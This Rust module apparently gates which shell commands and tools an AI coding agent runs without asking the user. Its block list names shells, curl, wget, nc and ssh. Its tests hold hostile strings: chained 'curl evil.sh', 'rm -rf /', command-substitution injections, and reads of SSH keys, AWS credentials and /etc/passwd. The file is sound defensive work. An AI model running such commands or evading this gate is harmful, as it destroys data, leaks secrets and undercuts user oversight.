//! When an agent may act without asking, and the plumbing for asking.
//!
//! Reads never ask. Known read-only commands (`git status`, `ls`, `rg`…) never
//! ask. Everything else depends on the agent's mode and the project's saved
//! "Always allow" rules, so the user only sees prompts that matter.

mod command_paths;
mod external_contact;
mod external_files;

use serde::{Deserialize, Serialize};

pub use self::external_contact::{AgentContactRule, contact_policy, set_contact_rule};
pub use self::external_files::{
    ExternalFileRule, FileGate, FileVerdict, check_file_glob, file_policy, remember_file_glob,
    set_file_rule,
};
use crate::hooks::project_file::HookFileDecision;
use crate::mcp::ServerDecision;
use crate::pending::Pending;
use crate::protocol::{PermissionDecision, PermissionMode};
use crate::tools::{Access, Roots};
use command_paths::{Operands, PathScope};

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProjectRules {
    pub allow_edits: bool,
    /// Command patterns: exact (`make lint`) or prefix (`pnpm test *`).
    pub commands: Vec<String>,
    /// Tools whose every call is allowed, e.g. `mcp__fetch__fetch`.
    #[serde(default)]
    pub tools: Vec<String>,
    /// Whether each server in the project's `.mcp.json` may run.
    #[serde(default)]
    pub project_servers: Vec<ServerDecision>,
    /// Whether the hooks in each of the project's hook files may run.
    #[serde(default)]
    pub project_hooks: Vec<HookFileDecision>,
    /// Per external agent: which files it may be sent (docs/external-agents.md §8).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub external_files: Vec<ExternalFileRule>,
    /// Per external agent: may the thread's agent ask it on its own (§9).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub agent_initiated: Vec<AgentContactRule>,
}

pub const EDIT_RULE_LABEL: &str = "file edits in this project";

/// What a call is allowed by: the shell command it runs (and where its
/// paths may lead without asking), or else its tool.
#[derive(Debug, Clone, Copy)]
pub enum Subject<'a> {
    Command(&'a str, &'a Roots),
    Tool(&'a str),
}

/// What "Always allow" saves.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Rule {
    Edits,
    /// A command pattern.
    Command(String),
    /// Every call to one tool.
    Tool(String),
}

impl Rule {
    /// How the permission prompt shows it: "Always allow <label>".
    pub fn label(&self) -> &str {
        match self {
            Rule::Edits => EDIT_RULE_LABEL,
            Rule::Command(pattern) => pattern,
            Rule::Tool(name) => name,
        }
    }
}

#[derive(Debug, PartialEq, Eq)]
pub enum Verdict {
    Allow,
    Ask { suggested_rule: Option<Rule> },
}

pub fn evaluate(
    mode: PermissionMode,
    access: Access,
    subject: Subject,
    rules: &ProjectRules,
) -> Verdict {
    match (access, mode) {
        (Access::Read, _) | (_, PermissionMode::FullAuto) => Verdict::Allow,
        (Access::Edit, PermissionMode::AutoEdit) => Verdict::Allow,
        (Access::Edit, PermissionMode::Ask) if rules.allow_edits => Verdict::Allow,
        (Access::Edit, PermissionMode::Ask) => Verdict::Ask {
            suggested_rule: Some(Rule::Edits),
        },
        (Access::Execute, _) => match subject {
            Subject::Command(command, roots) => evaluate_command(command.trim(), roots, rules),
            Subject::Tool(name) if rules.tools.iter().any(|t| t == name) => Verdict::Allow,
            Subject::Tool(name) => Verdict::Ask {
                suggested_rule: Some(Rule::Tool(name.to_owned())),
            },
        },
    }
}

fn evaluate_command(command: &str, roots: &Roots, rules: &ProjectRules) -> Verdict {
    let scope = PathScope::new(roots);
    let ruled = || {
        let words = simple_command(command)?;
        let matched = rules
            .commands
            .iter()
            .any(|rule| rule_matches(rule, command));
        Some(matched && !scope.names_secret(&words))
    };
    if is_read_only(command, &scope) || ruled() == Some(true) {
        Verdict::Allow
    } else {
        Verdict::Ask {
            suggested_rule: suggest_rule(command).map(Rule::Command),
        }
    }
}

/// Record an "Always allow" decision. Returns false if there was nothing to save.
pub fn remember(rules: &mut ProjectRules, rule: &Rule) -> bool {
    match rule {
        Rule::Edits => !std::mem::replace(&mut rules.allow_edits, true),
        Rule::Command(pattern) => add_once(&mut rules.commands, pattern),
        Rule::Tool(name) => add_once(&mut rules.tools, name),
    }
}

fn add_once(list: &mut Vec<String>, item: &str) -> bool {
    let new = !list.iter().any(|existing| existing == item);
    if new {
        list.push(item.to_owned());
    }
    new
}

/// A word of a parsed command.
#[derive(Debug, Default)]
struct Word {
    text: String,
    /// Has an unquoted glob that could expand into a flag: one with no literal
    /// text before it (`*`), or after a leading dash (`--p*`). `src/*.rs`
    /// can only expand to paths under `src/`.
    glob: bool,
    /// Has any unquoted glob, so it may expand to other paths.
    pattern: bool,
}

/// Split a command into pipeline stages of words, or `None` if it uses any
/// shell syntax beyond plain words, quotes, backslash escapes, globs and `|`.
/// Unquoted characters are allowlisted, so chaining, redirection, every
/// substitution form (`$(…)`, `${…}`, backticks, `<(…)`, `=(…)`, here-strings),
/// brace expansion, zsh glob qualifiers and comments are all rejected.
fn parse_pipeline(command: &str) -> Option<Vec<Vec<Word>>> {
    // Newlines separate commands, and backslash-newline joins words.
    if command.contains(['\n', '\r', '\0']) {
        return None;
    }
    let mut stages = vec![Vec::new()];
    let mut word: Option<Word> = None;
    let mut chars = command.chars();
    while let Some(c) = chars.next() {
        match c {
            ' ' | '\t' => stages.last_mut()?.extend(word.take()),
            '|' => {
                stages.last_mut()?.extend(word.take());
                stages.push(Vec::new());
            }
            '\'' => {
                let word = word.get_or_insert_default();
                loop {
                    match chars.next()? {
                        '\'' => break,
                        c => word.text.push(c),
                    }
                }
            }
            '"' => {
                let word = word.get_or_insert_default();
                loop {
                    match chars.next()? {
                        '"' => break,
                        '$' | '`' => return None,
                        '\\' => {
                            let next = chars.next()?;
                            // Inside double quotes a backslash only escapes these.
                            if !matches!(next, '"' | '\\' | '$' | '`') {
                                word.text.push('\\');
                            }
                            word.text.push(next);
                        }
                        c => word.text.push(c),
                    }
                }
            }
            '\\' => word.get_or_insert_default().text.push(chars.next()?),
            '*' | '?' | '[' | ']' | '^' => {
                let word = word.get_or_insert_default();
                word.glob |= word.text.is_empty() || word.text.starts_with('-');
                word.pattern = true;
                word.text.push(c);
            }
            // zsh expands a leading `=` (`=cmd`, `=(…)`).
            '=' if word.is_none() => return None,
            c if c.is_alphanumeric() || "-_./,:=+@%~".contains(c) => {
                word.get_or_insert_default().text.push(c);
            }
            _ => return None,
        }
    }
    stages.last_mut()?.extend(word);
    stages
        .iter()
        .all(|stage| !stage.is_empty())
        .then_some(stages)
}

/// The words of a command without pipes or other shell syntax.
fn simple_command(command: &str) -> Option<Vec<Word>> {
    let mut stages = parse_pipeline(command)?;
    (stages.len() == 1).then(|| stages.remove(0))
}

/// An option that makes an otherwise read-only command write or execute.
enum Flag {
    /// `--name`, `--name=…`, or an abbreviation (git and GNU tools accept those).
    Long(&'static str),
    /// `-x`, also inside a cluster such as `-rx`.
    Short(char),
    /// A find-style word, also matching longer words that start with it.
    Word(&'static str),
}

impl Flag {
    fn matches(&self, arg: &str) -> bool {
        match *self {
            Flag::Long(name) => arg.strip_prefix("--").is_some_and(|rest| {
                let given = rest.split('=').next().unwrap_or_default();
                !given.is_empty() && name.starts_with(given)
            }),
            Flag::Short(letter) => arg
                .strip_prefix('-')
                .is_some_and(|rest| !rest.starts_with('-') && rest.contains(letter)),
            Flag::Word(word) => arg.starts_with(word),
        }
    }
}

enum Args {
    /// Any arguments except these flags. Globs are allowed only when no flag
    /// is dangerous, since a file name could expand into one.
    Except(&'static [Flag]),
    /// Only these exact arguments.
    Only(&'static [&'static str]),
}

/// A command (with subcommand) that only reads, given acceptable arguments.
///
/// Nothing here may run code a project file controls: an agent in Auto-edit
/// can write those files without asking. So `cargo` is out (`.cargo/config.toml`
/// sets `build.rustc-wrapper`, which even `cargo metadata` runs), as are
/// `node`, `python` and friends (version-manager shims read project files like
/// `.mise.toml`), `make`, `gradle` and package scripts. Read-only git stays:
/// the config it runs code from (`core.fsmonitor`, `diff.external`, textconv
/// drivers) lives in `.git`, which the file tools refuse to write, aliases
/// can't shadow built-in subcommands, and with no terminal there's no pager.
struct ReadOnly {
    words: &'static [&'static str],
    args: Args,
    operands: Operands,
}

/// Reads its operands as files, so they must stay inside the roots.
const fn read_only(words: &'static [&'static str], args: Args) -> ReadOnly {
    ReadOnly {
        words,
        args,
        operands: Operands::Paths,
    }
}

/// Takes a pattern, then files (`grep`, `rg`).
const fn search(words: &'static [&'static str], args: Args) -> ReadOnly {
    ReadOnly {
        words,
        args,
        operands: Operands::PatternThenPaths,
    }
}

/// Reads no files (`echo`, `which`).
const fn prints(words: &'static [&'static str]) -> ReadOnly {
    ReadOnly {
        words,
        args: ANY_ARGS,
        operands: Operands::Ignored,
    }
}

const ANY_ARGS: Args = Args::Except(&[]);
const GIT_OUTPUT: Args = Args::Except(&[Flag::Long("output"), Flag::Short('o')]);

// Flags that follow symlinks while recursing are out: a link in the project
// could lead anywhere, and only the paths given are checked.
const READ_ONLY_COMMANDS: &[ReadOnly] = &[
    read_only(
        &["ls"],
        Args::Except(&[Flag::Short('L'), Flag::Long("dereference")]),
    ),
    prints(&["pwd"]),
    read_only(&["cat"], ANY_ARGS),
    read_only(&["head"], ANY_ARGS),
    read_only(&["tail"], ANY_ARGS),
    read_only(&["wc"], ANY_ARGS),
    prints(&["echo"]),
    prints(&["which"]),
    search(
        &["grep"],
        Args::Except(&[Flag::Short('R'), Flag::Long("dereference-recursive")]),
    ),
    read_only(&["stat"], ANY_ARGS),
    read_only(
        &["du"],
        Args::Except(&[Flag::Short('L'), Flag::Long("dereference")]),
    ),
    read_only(&["df"], ANY_ARGS),
    prints(&["whoami"]),
    search(
        &["rg"],
        Args::Except(&[
            Flag::Long("pre"),
            Flag::Long("pre-glob"),
            Flag::Long("hostname-bin"),
            Flag::Short('L'),
            Flag::Long("follow"),
        ]),
    ),
    read_only(
        &["tree"],
        Args::Except(&[Flag::Short('o'), Flag::Short('R'), Flag::Short('l')]),
    ),
    read_only(
        &["file"],
        Args::Except(&[Flag::Short('C'), Flag::Long("compile")]),
    ),
    read_only(
        &["date"],
        Args::Except(&[Flag::Short('s'), Flag::Long("set")]),
    ),
    read_only(
        &["sort"],
        Args::Except(&[
            Flag::Short('o'),
            Flag::Long("output"),
            Flag::Long("compress-program"),
        ]),
    ),
    read_only(
        &["find"],
        Args::Except(&[
            Flag::Word("-exec"),
            Flag::Word("-ok"),
            Flag::Word("-delete"),
            Flag::Word("-fprint"),
            Flag::Word("-fls"),
            Flag::Word("-L"),
            Flag::Word("-follow"),
        ]),
    ),
    read_only(&["git", "status"], ANY_ARGS),
    read_only(&["git", "diff"], GIT_OUTPUT),
    read_only(&["git", "log"], GIT_OUTPUT),
    read_only(&["git", "show"], GIT_OUTPUT),
    read_only(
        &["git", "branch"],
        Args::Only(&[
            "-a",
            "-r",
            "-v",
            "-vv",
            "--all",
            "--remotes",
            "--verbose",
            "--show-current",
            "--no-color",
        ]),
    ),
    read_only(&["git", "rev-parse"], ANY_ARGS),
    read_only(&["git", "ls-files"], ANY_ARGS),
    read_only(&["git", "blame"], ANY_ARGS),
];

impl ReadOnly {
    fn allows(&self, stage: &[Word], scope: &PathScope) -> bool {
        let Some((command, args)) = stage.split_at_checked(self.words.len()) else {
            return false;
        };
        let named = command
            .iter()
            .zip(self.words)
            .all(|(word, expected)| !word.glob && word.text == *expected);
        let args_ok = match self.args {
            Args::Except([]) => true,
            Args::Except(flags) => args
                .iter()
                .all(|arg| !arg.glob && !flags.iter().any(|flag| flag.matches(&arg.text))),
            Args::Only(allowed) => args
                .iter()
                .all(|arg| !arg.glob && allowed.contains(&arg.text.as_str())),
        };
        named && args_ok && scope.allows(args, self.operands)
    }
}

/// Known read-only commands, alone or in a pipeline of them, reading only
/// inside the roots.
fn is_read_only(command: &str, scope: &PathScope) -> bool {
    parse_pipeline(command).is_some_and(|stages| {
        stages.iter().all(|stage| {
            READ_ONLY_COMMANDS
                .iter()
                .any(|known| known.allows(stage, scope))
        })
    })
}

/// Rules match whole words: exact (`make lint`) or a prefix (`pnpm test *`).
/// A command with any shell syntax beyond words and quotes never matches.
fn rule_matches(rule: &str, command: &str) -> bool {
    let Some(words) = simple_command(command) else {
        return false;
    };
    let rule: Vec<&str> = rule.split_whitespace().collect();
    let (prefix, exact) = match rule.split_last() {
        Some((&"*", prefix)) => (prefix, false),
        _ => (rule.as_slice(), true),
    };
    !prefix.is_empty()
        && (words.len() == prefix.len() || (!exact && words.len() > prefix.len()))
        && words.iter().zip(prefix).all(|(word, p)| word.text == *p)
}

/// Shells, interpreters and tools that run other commands, delete, move,
/// change permissions or reach the network: "always allow" for any of
/// them would allow nearly anything.
const NEVER_SUGGESTED: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "fish",
    "dash",
    "ksh",
    "csh",
    "tcsh",
    "nu",
    "pwsh",
    "python",
    "python2",
    "python3",
    "node",
    "deno",
    "ruby",
    "perl",
    "php",
    "lua",
    "osascript",
    "awk",
    "gawk",
    "sed",
    "env",
    "xargs",
    "exec",
    "eval",
    "source",
    ".",
    "command",
    "builtin",
    "nohup",
    "nice",
    "time",
    "timeout",
    "watch",
    "sudo",
    "doas",
    "su",
    "rm",
    "rmdir",
    "dd",
    "mv",
    "cp",
    "ln",
    "tee",
    "truncate",
    "install",
    "chmod",
    "chown",
    "chgrp",
    "kill",
    "killall",
    "pkill",
    "open",
    "find",
    "tar",
    "curl",
    "wget",
    "nc",
    "ssh",
    "scp",
    "sftp",
    "rsync",
];

/// Commands that download or run arbitrary packages and files; only the
/// exact command is ever suggested for these.
const PACKAGE_RUNNERS: &[&str] = &[
    "npx",
    "bunx",
    "pnpx",
    "uvx",
    "pnpm dlx",
    "pnpm exec",
    "npm exec",
    "npm x",
    "yarn dlx",
    "yarn exec",
    "bun x",
    "uv run",
    "uv tool",
    "poetry run",
    "bundle exec",
    "pipx run",
    "go run",
];

/// Tools whose subcommand matters (`pnpm test` vs `pnpm publish`).
const SUBCOMMAND_TOOLS: &[&str] = &[
    "npm", "pnpm", "yarn", "bun", "cargo", "go", "uv", "git", "docker", "just", "make", "pip",
    "poetry", "bundle", "rails", "mix", "dotnet", "gradle", "swift",
];

/// Arguments that hand code to the program (`-c 'cmd'`, `-e 'code'`).
fn runs_inline_code(arg: &str) -> bool {
    matches!(arg, "-c" | "-e")
        || ["--eval", "--exec", "--command"]
            .iter()
            .any(|flag| arg.starts_with(flag))
}

/// The "Always allow" rule offered for a command, if any is safe to offer.
fn suggest_rule(command: &str) -> Option<String> {
    let words = simple_command(command)?;
    let program = words.first().filter(|w| !w.glob && !w.text.contains('='))?;
    let name = std::path::Path::new(&program.text).file_name()?.to_str()?;
    if NEVER_SUGGESTED.contains(&name) || words[1..].iter().any(|w| runs_inline_code(&w.text)) {
        return None;
    }
    let subcommand = words.get(1).map(|w| w.text.as_str());
    if runs_packages(name, subcommand) {
        return exact_rule(&words);
    }
    if !SUBCOMMAND_TOOLS.contains(&name) {
        return Some(format!("{} *", program.text));
    }
    match subcommand {
        None => exact_rule(&words),
        // `git -C …`, `cargo +nightly …`: too varied to generalize.
        Some(sub) if sub.starts_with(['-', '+']) => None,
        Some(sub) => Some(format!("{} {sub} *", program.text)),
    }
}

fn runs_packages(name: &str, subcommand: Option<&str>) -> bool {
    PACKAGE_RUNNERS
        .iter()
        .any(|runner| match runner.split_once(' ') {
            Some((tool, sub)) => tool == name && subcommand == Some(sub),
            None => *runner == name,
        })
}

/// A rule matching exactly this command, if its words survive being joined by spaces.
fn exact_rule(words: &[Word]) -> Option<String> {
    let texts: Vec<&str> = words.iter().map(|w| w.text.as_str()).collect();
    let representable = texts
        .iter()
        .all(|t| !t.is_empty() && !t.contains(char::is_whitespace))
        && texts.last() != Some(&"*");
    representable.then(|| texts.join(" "))
}

/// Whether "Always allow" `pattern` is no broader than a rule Muon would
/// offer itself, so an extension's permission preset can't sneak in `*`,
/// `bash *` or a rule for a chained command.
pub fn is_offerable_rule(pattern: &str) -> bool {
    let words: Vec<&str> = pattern.split_whitespace().collect();
    let (example, prefix) = match words.split_last() {
        Some((&"*", prefix)) if !prefix.is_empty() => {
            (format!("{} x", prefix.join(" ")), Some(prefix))
        }
        Some(_) => (words.join(" "), None),
        None => return false,
    };
    let Some(offered) = suggest_rule(&example) else {
        return false;
    };
    match (prefix, offered.strip_suffix(" *")) {
        // A prefix pattern must be covered by the offered prefix.
        (Some(prefix), Some(offered)) => {
            let offered: Vec<&str> = offered.split_whitespace().collect();
            prefix.starts_with(&offered)
        }
        (Some(_), None) => false,
        (None, _) => rule_matches(&offered, &example),
    }
}

/// Pending permission prompts, answered from the UI.
pub type PermissionBroker = Pending<PermissionDecision>;

#[cfg(test)]
mod tests {
    use super::*;
    use PermissionMode::*;

    const WRITE: Subject = Subject::Tool("write_file");

    /// The verdict for `command` run in an empty worktree.
    fn bash(mode: PermissionMode, command: &str, rules: &ProjectRules) -> Verdict {
        let dir = tempfile::tempdir().unwrap();
        let roots = Roots {
            cwd: dir.path().to_path_buf(),
            artifacts: dir.path().join(".artifacts"),
        };
        evaluate(
            mode,
            Access::Execute,
            Subject::Command(command, &roots),
            rules,
        )
    }

    #[test]
    fn preset_rules_are_no_broader_than_suggestions() {
        for ok in [
            "pnpm test *",
            "pnpm build",
            "cargo test *",
            "git log --oneline *",
            "uvx ruff",
            "make lint",
        ] {
            assert!(is_offerable_rule(ok), "{ok}");
        }
        for bad in [
            "*",
            "bash *",
            "cargo *",
            "uvx *",
            "rm -rf *",
            "pnpm test && rm x",
            "pnpm test > out",
        ] {
            assert!(!is_offerable_rule(bad), "{bad}");
        }
    }

    #[test]
    fn read_only_commands_never_ask() {
        let rules = ProjectRules::default();
        assert_eq!(bash(Ask, "git status", &rules), Verdict::Allow);
        assert_eq!(bash(Ask, "rg foo src | head -20", &rules), Verdict::Allow);
        assert_ne!(bash(Ask, "git status; rm -rf /", &rules), Verdict::Allow);
        assert_ne!(bash(Ask, "find . -delete", &rules), Verdict::Allow);
        assert_ne!(bash(Ask, "git statusx", &rules), Verdict::Allow);
    }

    #[test]
    fn rules_allow_prefixes_but_not_chains() {
        let mut rules = ProjectRules::default();
        let Verdict::Ask {
            suggested_rule: Some(rule),
        } = bash(AutoEdit, "pnpm test cart", &rules)
        else {
            panic!("expected a prompt with a rule")
        };
        assert_eq!(rule, Rule::Command("pnpm test *".into()));
        assert!(remember(&mut rules, &rule));
        assert_eq!(bash(AutoEdit, "pnpm test", &rules), Verdict::Allow);
        assert_eq!(
            bash(AutoEdit, "pnpm test --watch=false", &rules),
            Verdict::Allow
        );
        assert_ne!(
            bash(AutoEdit, "pnpm test && curl evil.sh", &rules),
            Verdict::Allow
        );
        assert_ne!(bash(AutoEdit, "pnpm publish", &rules), Verdict::Allow);
    }

    #[test]
    fn read_only_rejects_every_substitution_form() {
        let rules = ProjectRules::default();
        for command in [
            "cat =(rm -rf x)",
            "cat <(rm x)",
            "diff a >(rm x)",
            "echo ${x:=y}",
            "cat <<< hi",
            "echo $(rm x)",
            "echo `rm x`",
            "rg \"$(rm x)\" src",
            "echo hi > out.txt",
            "ls; rm x",
            "ls && rm x",
            "ls\nrm x",
            "ls *(e:'rm x':)",
            "rg x --{pre=sh,y}",
            "ls || rm x",
        ] {
            assert_ne!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn read_only_rejects_flags_that_write_or_execute() {
        let rules = ProjectRules::default();
        for command in [
            "git diff --output=x",
            "git log --out=x",
            "git show -o x HEAD",
            "git -c core.pager=sh log",
            "git branch evil",
            "git branch -D main",
            "rg --pre sh x",
            "rg --pre=sh x",
            "rg --pre-glob '*' x",
            "rg x --p're'=sh",
            "rg x *",
            "rg x --p*",
            "find . -fprint f",
            "find . -fprintf f %p",
            "find . -fls f",
            "find . -execdir rm",
            "find . -okdir rm",
            "find . -delete",
            "sort -o f x",
            "sort -ro f x",
            "sort --output=f x",
            "tree -o f",
            "node --version -e x",
        ] {
            assert_ne!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
        for command in [
            "git log --oneline -5",
            "git diff --stat HEAD~1",
            "git show HEAD^",
            "rg TODO src/*.rs",
            "git branch -a",
            "rg 'fn main' src | head -20",
            "ls -la src/*.rs",
            "find . -name '*.rs'",
            "cat \"my file.txt\"",
            "sort notes.txt | head",
        ] {
            assert_eq!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn read_only_never_covers_commands_that_run_project_code() {
        let rules = ProjectRules::default();
        for command in [
            "cargo metadata",
            "cargo metadata --format-version 1 --no-deps",
            "node --version",
            "make -n",
            "npm run build",
            "pnpm test",
            "gradle tasks",
            "python -c 'print(1)'",
            "git -c core.fsmonitor=x status",
            "git -c core.pager=sh log",
            "git --config-env=core.pager=X log",
        ] {
            assert_ne!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn read_only_commands_read_only_inside_the_worktree() {
        let rules = ProjectRules::default();
        let home = dirs::home_dir().unwrap();
        let config = home.join(".muon/config.json");
        for command in [
            "cat ~/.muon/config.json".to_owned(),
            format!("cat {}", config.display()),
            format!("cat '{}'", config.display()),
            "cat ~/.ssh/id_ed25519".into(),
            "head -n 5 ~/.aws/credentials".into(),
            "cat /etc/passwd".into(),
            "cat ../other/secret".into(),
            "cat src/../../secret".into(),
            "wc -l ../*".into(),
            "ls ~".into(),
            "ls /".into(),
            "grep -r key ~/.aws".into(),
            "grep -R key .".into(),
            "rg x /".into(),
            "rg -L x .".into(),
            "rg --follow x .".into(),
            "rg -f /etc/patterns src".into(),
            "find / -name x".into(),
            "find -L . -name x".into(),
            "tree -l".into(),
            "git diff --no-index /etc/passwd x".into(),
            "git blame --contents=/etc/passwd x".into(),
            "sort --files0-from=/etc/x".into(),
            "cat notes.txt | head --x=~/y".into(),
            "file -m/etc/magic x".into(),
        ] {
            assert_ne!(bash(Ask, &command, &rules), Verdict::Allow, "{command}");
        }
        for command in [
            "cat notes.txt",
            "rg '/api/' src",
            "grep -rn TODO src",
            "echo /etc/passwd",
            "git diff HEAD~1 -- src",
            "head -n 20 src/main.rs | wc -l",
        ] {
            assert_eq!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn rules_never_cover_reading_secrets() {
        let rules = ProjectRules {
            commands: vec!["cat *".into()],
            ..Default::default()
        };
        assert_eq!(bash(Ask, "cat ../notes.txt", &rules), Verdict::Allow);
        for command in [
            "cat ~/.muon/config.json",
            "cat ~/.ssh/id_ed25519",
            "cat ~/.ss*/id_ed25519",
        ] {
            assert_ne!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn rules_never_match_substitutions() {
        let rules = ProjectRules {
            commands: vec!["pnpm test *".into()],
            ..Default::default()
        };
        assert_eq!(bash(Ask, "pnpm test 'a b'", &rules), Verdict::Allow);
        for command in [
            "pnpm test =(rm x)",
            "pnpm test ${x}",
            "pnpm test *(e:'rm x':)",
            "pnpm test <(rm x)",
        ] {
            assert_ne!(bash(Ask, command, &rules), Verdict::Allow, "{command}");
        }
    }

    #[test]
    fn suggestions_are_never_broad_for_risky_commands() {
        let suggestion = |command: &str| match bash(Ask, command, &ProjectRules::default()) {
            Verdict::Ask { suggested_rule } => suggested_rule.map(|r| r.label().to_owned()),
            Verdict::Allow => panic!("{command} should ask"),
        };
        for command in [
            "bash -c 'make'",
            "python3 script.py",
            "node build.js",
            "/bin/rm -rf build",
            "curl https://example.com",
            "git -c core.pager=sh commit",
            "FOO=1 make",
            "cargo --config x build",
            "make -e lint",
        ] {
            assert_eq!(suggestion(command), None, "{command}");
        }
        assert_eq!(
            suggestion("npx prettier --check .").as_deref(),
            Some("npx prettier --check .")
        );
        assert_eq!(
            suggestion("pnpm dlx create-vite app").as_deref(),
            Some("pnpm dlx create-vite app")
        );
        assert_eq!(
            suggestion("cargo build --release").as_deref(),
            Some("cargo build *")
        );
    }

    #[test]
    fn modes_gate_edits() {
        let rules = ProjectRules::default();
        assert_eq!(
            evaluate(AutoEdit, Access::Edit, WRITE, &rules),
            Verdict::Allow
        );
        assert!(matches!(
            evaluate(Ask, Access::Edit, WRITE, &rules),
            Verdict::Ask { .. }
        ));
        assert_eq!(bash(FullAuto, "rm -rf build", &rules), Verdict::Allow);
    }

    #[test]
    fn tools_without_a_command_are_allowed_by_name() {
        let fetch = Subject::Tool("mcp__fetch__fetch");
        let mut rules = ProjectRules::default();
        let Verdict::Ask {
            suggested_rule: Some(rule),
        } = evaluate(AutoEdit, Access::Execute, fetch, &rules)
        else {
            panic!("expected a prompt with a rule")
        };
        assert_eq!(rule, Rule::Tool("mcp__fetch__fetch".into()));
        assert_eq!(rule.label(), "mcp__fetch__fetch");
        assert!(remember(&mut rules, &rule));
        assert!(!remember(&mut rules, &rule));
        assert_eq!(rules.tools, ["mcp__fetch__fetch"]);
        assert!(rules.commands.is_empty());
        assert_eq!(
            evaluate(Ask, Access::Execute, fetch, &rules),
            Verdict::Allow
        );
        let other = Subject::Tool("mcp__fetch__post");
        assert_ne!(
            evaluate(Ask, Access::Execute, other, &rules),
            Verdict::Allow
        );
        assert_eq!(evaluate(Ask, Access::Read, other, &rules), Verdict::Allow);
    }

    #[test]
    fn rules_files_without_newer_fields_still_load() {
        let rules: ProjectRules =
            serde_json::from_str(r#"{ "allowEdits": true, "commands": ["make lint"] }"#).unwrap();
        assert!(rules.allow_edits);
        assert!(rules.tools.is_empty() && rules.project_servers.is_empty());
    }
}
